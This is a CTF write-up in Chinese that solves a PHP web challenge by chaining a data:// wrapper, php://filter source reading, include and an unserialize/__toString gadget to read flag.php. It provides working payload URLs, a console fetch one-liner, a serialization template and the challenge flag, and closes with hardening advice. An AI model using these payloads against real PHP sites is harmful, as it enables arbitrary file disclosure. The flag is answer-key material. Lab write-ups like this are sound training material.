---
title: "【web】 BUUCTF-ZJCTF2019-NeverGiveUp"
date: 2026-12-31 10:05:00
tags:
  - CTF
  - 文件包含
  - 反序列化
  - data伪协议
  - php://filter
  - __toString
categories: buuctf-CTF-web
---

# [ZJCTF 2019] Never Give Up（data:// + include + unserialize 三关串联）— Writeup

## 一、题目信息

| 项目 | 内容 |
|---|---|
| 题目来源 | ZJCTF 2019（BUUCTF 同款题目 Never Give Up / 极客大挑战变体） |
| 平台 | CTF2（`env.ctf2.wetolink.com` 动态靶机，带倒计时） |
| 分类 | WEB / PHP / **反序列化**、**文件包含**、**伪协议** |
| 考点 | `data://` 破"读文件内容全等比较"→ `php://filter` 读隐藏文件源码 → `include` 导入类定义 → `unserialize` + `__toString` 触发读 flag |
| 源码获取 | 首页直接 `highlight_file` 全量给出（本题唯一入口信息） |
| 工具 | 浏览器（整条 URL 即 payload） |

## 二、考点判断

打开页面就是 `highlight_file(__FILE__)` 输出的完整源码（见附录 A）。三个 GET 参数 `text`、`file`、`password`，各把一道关。把源码的判断逻辑抽象出来：

| 参数 | 检查 | 卡点本质 |
|---|---|---|
| `text` | `file_get_contents($text)==="welcome to the zjctf"`（严格 `===`） | 要一个"内容恰好是这句字符串"的文件 |
| `file` | `preg_match("/flag/")` → 不能含字面 `flag`；然后 `include($file)` | 不能包含 flag.php，但可以包含别的 |
| `password` | `unserialize($password); echo $password;` | 反序列化用户输入 + 对象被 echo |

注释 `//useless.php`（`//flag.php`）是出题人给的路线图：**先读 useless.php 的源码 → 照它的类构造序列化串 → echo 触发魔术方法读 flag.php**。三关串联，任何一关断链都白搭。

## 三、攻击流程（三关详解）

### 第一关：`data://` 造文件

```php
if(isset($text)&&(file_get_contents($text,'r')==="welcome to the zjctf")){
```

不用真去找一个内容为这句的文件——`file_get_contents` 走 PHP 流包装器，`data://` 伪协议直接把字符串当文件内容：

```
text=data://text/plain,welcome to the zjctf
```

- 空格用 `%20`（URL 编码），但**句尾不能多空格**（`===` 全等比较，见踩坑 1）；
- 同族替代：`php://input` + POST body 也可以，但 GET 参数场景 `data://` 最省事。

### 第二关：`php://filter` 读 useless.php 源码

正则拦 `$file` 里的字面 `flag`，没拦 `useless`——所以直接用 filter 把 useless.php 的源码 base64 化读出来（base64 防止被 PHP 解析执行）：

```
file=php://filter/read=convert.base64-encode/resource=useless.php
```

回显（实测）：

```
PD9waHAgIAoKY2xhc3MgRmxhZ3sgIC8vZmxhZy5waHAgIAogICAgcHVibGljICRmaWxlOyAg
CiAgICBwdWJsaWMgZnVuY3Rpb24gX190b3N0cmluZygpeyAgCiAgICAgICAgaWYoaXNzZXQo
...
```

`atob()` 解码得到 useless.php 真身：

```php
<?php
class Flag{  //flag.php
    public $file;
    public function __toString(){
        if(isset($this->file)){
            echo file_get_contents($this->file);
            echo "<br>";
            return ("U R SO CLOSE!///COME ON PLZ");
        }
    }
}
?>
```

攻击面成型：`echo $password` 会把对象当字符串输出 → 隐式调用 `__toString()` → `file_get_contents($this->file)`。**$file 指哪读哪，而 `$password` 参数不受 `preg_match("/flag/")` 约束**——序列化串里可以明着写 `flag.php`。

### 第三关：构造序列化串 + 正常包含 useless.php

序列化串怎么算出来的（逐字段对照）：

| 片段 | 含义 |
|---|---|
| `O:4:"Flag"` | 对象，类名 `Flag`（4 字符）——类名/属性名必须与 useless.php 里的定义**逐字一致**，否则 unserialize 返回 false |
| `:1:{...}` | 1 个属性 |
| `s:4:"file"` | 属性名（4 字符），对应 `public $file` |
| `s:8:"flag.php"` | 属性值（8 字符）→ `__toString` 里 `file_get_contents` 的目标 |

两条路任选其一：

- **手拼**：`O:4:"Flag":1:{s:4:"file";s:8:"flag.php";}`
- **本地生成**：`echo serialize(new Flag());`（需要本地有同样类定义）

注意第二步**不能再用 filter**：必须 `file=useless.php` 正常包含，让 `class Flag` 定义进入当前作用域，`unserialize` 才能实例化出 `Flag` 类的对象。这是"读源码用 filter、拿对象用真包含"的分水岭。

### 最终 payload（整条 URL）

```
https://<靶机>/?text=data://text/plain,welcome%20to%20the%20zjctf&file=useless.php&password=O:4:"Flag":1:{s:4:"file";s:8:"flag.php";}
```

或者直接F12在控制台输入：

`fetch("/?text="+encodeURIComponent("data://text/plain,welcome to the zjctf")+"&file=useless.php&password="+encodeURIComponent('O:4:"Flag":1:{s:4:"file";s:8:"flag.php";}')).then(r=>r.text()).then(t=>console.log(t.match(/CTF2\{[^}]+\}/)[0]))`



## 四、实录

| 步骤 | URL/参数 | 回显要点 |
|---|---|---|
| 1 | `?text=data://text/plain,welcome to the zjctf&file=php://filter/.../resource=useless.php` | `<h1>welcome to the zjctf</h1>` + `PD9waHAgIAoK...` base64 |
| 2 | base64 解码（`atob`） | `class Flag{...}` 完整源码 |
| 3 | `&file=useless.php&password=O:4:"Flag":1:{s:4:"file";s:8:"flag.php";}` | 见下 |

最终响应原文（关键行）：

```
<br><h1>welcome to the zjctf</h1></br>
<br>oh u find it </br>
<!--but i cant give it to u now-->
<?php
if(2===3){
	return ("CTF2{e4cc8f1a-797c-4200-866c-e1c128f96a50}");
}
?>
<br>U R SO CLOSE !///COME ON PLZ
```

双证据互相咬合：
1. `file_get_contents` 输出：`oh u find it` + flag.php 源码（`2===3` 永远不成立，但源码被读出来了，flag 看得见）；
2. 尾部 `U R SO CLOSE !///COME ON PLZ` 恰是 `__toString()` 的 return 值——说明对象确实是 `Flag` 实例、include 和反序列化都成功。

链路自证完整：`data://`（第一关）→ `include useless.php`（类导入）→ `unserialize`（对象成型）→ `echo` → `__toString` → `file_get_contents("flag.php")`（源码到手）。

## 五、：序列化串的三个要素是怎么“知道”的（`file`、`flag.php`、`O:` 的来源）

很多人看 WP 卡在这一步：`O:4:"Flag":1:{s:4:"file";s:8:"flag.php";}` 里的 `file` 从哪来？`flag.php` 从哪来？这一节单独拆开——它们不是“背来的”，是**从类定义里抄 + 按攻击面选 + 按 PHP 语法拼**三个动作的产物。

### 5.1 `s:4:"file"` ← 抄类定义（useless.php）

序列化串的硬规则：**类名、属性名必须与目标类定义逐字一致**。不一致的后果是 unserialize 静默降级（对象属性丢失、`isset($this->file)` 不成立），没有任何报错。所以属性名叫什么，不由攻击者定，由 useless.php 里的类说了算：

```php
class Flag{          // ← 类名 Flag → O:4:"Flag" 的来源
    public $file;    // ← 属性名 file → s:4:"file" 的来源
    public function __toString(){
        ...
        echo file_get_contents($this->file);   // ← 攻击面：$file 指哪读哪
}
```

拿到这三个要素的**前置动作**就是第二关的 php://filter 读源码——先读、再抄、后拼。顺序不能反。

### 5.2 `s:8:"flag.php"` ← 按攻击面选目标（探出来的，不是知道的）

`__toString` 里的原语是 `file_get_contents($this->file)`，含义是**读任意路径的文件**。属性值填什么，取决于“flag 藏在哪个文件里”。确定它的依据按优先级：

| 依据 | 本题的兑现 |
|---|---|
| 源码注释（出题人路线图） | `class Flag{ //flag.php`——注释直接点 flag 藏在 flag.php |
| 入口注释 | `include($file); //useless.php`——告诉你第二步该包含谁 |
| 题目惯例 | web 根目录 flag.php 是这类题默认布局 |
| 兜底：试探 | `flag.php`、`../flag.php`、`/flag`，命中哪个读哪个 |

所以**这个值是“选/探”出来的**：原语是读文件 → 目标是藏 flag 的文件 → 注释+惯例给出候选 → 试探确认。换一道题（类名变 File、属性变 path、flag 藏 /f1ag），方法一模一样重新走：抄类名属性名、按原语重选值。

### 5.3 `O:` 前缀 ← PHP 语法本身（与 `a:` 数组的致命区别）

- **对象** `O:4:"Flag":1:{...}`：unserialize 后是类实例，**echo 时触发 `__toString`**，攻击链成立；
- **数组** `a:1:{s:4:"file";s:8:"flag.php";}`：echo 只会输出字面量 `Array`（PHP 数组不能字符串化），**`__toString` 根本不会触发，链路直接断**。

很多人演示 `serialize(['file'=>'flag.php'])` 得到的 `a:` 串能用，那是因为有些题不走 `__toString` 而走 `__wakeup`/`__destruct`（不吃“字符串化”这个触发器），或者注入点直接把数组成员注入后续 SQL。**本题吃的是 `echo $password` → 字符串化 → `__toString` 这条触发器，必须用 `O:` 对象版。**

### 5.4 完整决策流程图（换题照此重走）

```
入口源码（highlight_file 给的）
    ↓ 分析触发器：echo $password → 对象字符串化 → __toString 是攻击面 → 必须用 O: 对象
    ↓
php://filter 读 useless.php（前置：必须先拿到类定义）
    ↓ 提取三要素：类名 Flag / 属性名 file / 危险行为 file_get_contents($this->file)
    ↓
属性值选什么？→ 原语是“读任意文件” → 指向 flag 藏身处
    ↓ 依据：类定义注释 //flag.php + 题目惯例 → 候选 flag.php
    ↓（不确定时试探：flag.php / ../flag.php / /flag …）
    ↓
拼序列化串：O:4:"Flag":1:{s:4:"file";s:8:"flag.php";}
    ↓ 三参数提交
    ↓
双证据确认：读到 flag.php 源码 + 尾部出现 `U R SO CLOSE !//COME ON PLZ`（__toString 的 return 值）
```

一句话总结：**`file` 是抄类定义的，`flag.php` 是按“读任意文件”原语+注释提示选的目标，`O:` 还是 `a:` 由触发器是 `__toString` 还是 `__wakeup` 决定。** payload 是“推导”出来的，不是“背”出来的——背 payload 的人换一道题就卡死，推导的人换个题照跑。

## 六、知识点总结

### 6.1 PHP 流包装器家族（本题用到两个）

| 协议 | 用途 | 本题位置 |
|---|---|---|
| `data://text/plain,<内容>` | 把字符串当文件内容读 | 破第一关"读文件内容比较" |
| `php://filter/read=convert.base64-encode/resource=x` | 读任意文件源码且不被解析 | 读 useless.php |
| `php://input` | POST body 当流 | data:// 被禁时的替补 |
| `file://`、`zip://`、`phar://` | 其他载体 | 本题未用，phar 反序列化是兄弟考点 |

### 6.2 反序列化触发链

```
unserialize($password)          ← 用户可控输入
    → 对象成型（需要类定义先被 include）
echo $password                  ← 隐式字符串化
    → __toString()              ← 魔术方法入口
    → file_get_contents($this->file)   ← 类里藏的行为=读 flag
```

魔术方法速查（触发时机）：

| 方法 | 触发 |
|---|---|
| `__toString` | echo/字符串拼接/strlen 等把对象当字符串 |
| `__wakeup` | unserialize 时立刻调 |
| `__destruct` | 对象销毁时（脚本结束统一触发） |
| `__get/__set` | 访问不存在的属性 |
| `__call` | 调不存在的方法 |

### 6.3 include 的两种用法是两条路

- **filter 包含（读源码）**：`include("php://filter/...")`——目标文件被 base64 回显，不执行、不导出定义；
- **真包含（导出定义）**：`include("useless.php")`——文件被解析执行，其中的 class/function 进入全局作用域，供后续代码使用。**本题两步各用一种，顺序不可换。**

### 6.4 防御视角（写报告时直接摘）

1. `include($file)` 参数用户可控 = 最直接 RCE 面；用白名单映射，不直接拼路径；
2. `unserialize(用户输入)` 一律禁止；就算类里没危险方法，后续引入的类随时可能形成 POP 链；
3. `file_get_contents`/`include` 的流包装器应在 php.ini 关闭：`allow_url_include=Off`、`allow_url_fopen=Off`（data://、php://filter 对应受影响）；
4. "兜底分支"不该泄露源码：`highlight_file(__FILE__)` 等于把攻击面全部摊给攻击者；生产环境统一错误页。

## 七、Flag

```
CTF2{e4cc8f1a-797c-4200-866c-e1c128f96a50}
```

flag 藏在 `flag.php` 的 `return` 语句里（`if(2===3)` 永不为真，但文件源码被 `file_get_contents` 读出来，flag 即可见）——所以直接访问 flag.php 永远拿不到，必须走进类里的 `__toString`，这正是"无用文件（useless.php）→ 有用类"的题目命名梗。

## 附录 A：入口源码（highlight_file 给出的全部）

```php
<?php
$text = $_GET["text"];
$file = $_GET["file"];
$password = $_GET["password"];
if(isset($text)&&(file_get_contents($text,'r')==="welcome to the zjctf")){
	echo "<br><h1>".file_get_contents($text,'r')."</h1></br>";
	if(preg_match("/flag/",$file)){
		echo "Not now!";
		exit();
	}else{
		include($file);  //useless.php
		$password = unserialize($password);
		echo $password;
	}
}
else{
	highlight_file(__FILE__);
}
?>
```

## 附录 B：payload 速查

```
第一关（data造文件 + filter读源码）：
?text=data://text/plain,welcome%20to%20the%20zjctf
&file=php://filter/read=convert.base64-encode/resource=useless.php

第三关（真包含 + 反序列化）：
&file=useless.php
&password=O:4:"Flag":1:{s:4:"file";s:8:"flag.php";}

序列化串模板：
O:<类名长度>:"<类名>":<属性数>:{s:<名长>:"<属性名>";s:<值长>:"<值>";}
```

## 附录 C：判据口诀（出错时按此定位）

| 页面现象 | 断点位置 | 修法 |
|---|---|---|
| 高亮 PHP 源码 | 第一关没过（兜底） | 查 text 值/尾空格 |
| `Not now!` | `$file` 含字面 `flag` | 换成 useless.php 或 filter |
| 只有 `<h1>welcome</h1>` 没下文 | include/反序列化没成功 | 查 file 是否真包含、序列化长度 |
| 页面多了 `U R SO CLOSE` | 第三关已通 | 找 flag.php 输出即可 |

